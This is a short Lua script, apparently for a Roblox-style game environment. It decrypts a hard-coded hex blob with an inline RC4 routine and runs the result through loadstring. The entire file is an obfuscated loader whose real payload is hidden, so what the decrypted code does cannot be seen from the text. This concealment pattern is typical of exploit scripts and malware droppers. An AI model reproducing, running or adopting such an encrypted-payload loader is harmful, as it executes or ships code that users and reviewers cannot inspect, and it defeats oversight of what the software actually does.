--[[ ⚓ El Capitan on top ]]
local k="f316bb7d4cb204b0825bf31e64158506152822500df1a7b17fa6a519c317ff66"
local d="5cfc8ea6d79dba8ef990f40faf9c2fd3f14b1f281364bda1e3b1c00bcf7e2164f2962966f0f4f9cf7d743a578198eb9804491bcda7eeeae9f5415bac7c1a894bccad6c2c0b02227188ed3c05e74d5ce33cde1f3efbe015c5d0fc4210014d058e0ac137c86e84203b8da0e5683b17be88fb19ecd72c774a3297df5929fa654c9bab42ed41b05dac8ecc6f6025c870588c69de4009745c1997941d0634a725ad86b296f46147dd0fe29dec4e5a385c53955d21ce16fa5b4b2d6773d53d2e363311e9a2147efcbb2d94400d66c987e915314e53031d1716c33f10dcf800200590483eb68cc490f84029ccb2f000b688e19be0f4077af89f3ab4037c71cebd74ec95d7ffed0d25aaa1bd5bede0db7a473ce6180cf8779a0fd0119cfd15952bcf4527cacbb8429843948c5431c9f83cb7194c4f9858a6c13823440c5b77b7997ad20b3018aff40aba482bc6515d4be20531a3bae69ccc498c931eb4d7642bac96a370a57c20626c58c1381fff24b889855fd910335212d038e30207cc53960b3d7a84b3c5d31305e6047871b02b1b37cdca7bfb"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
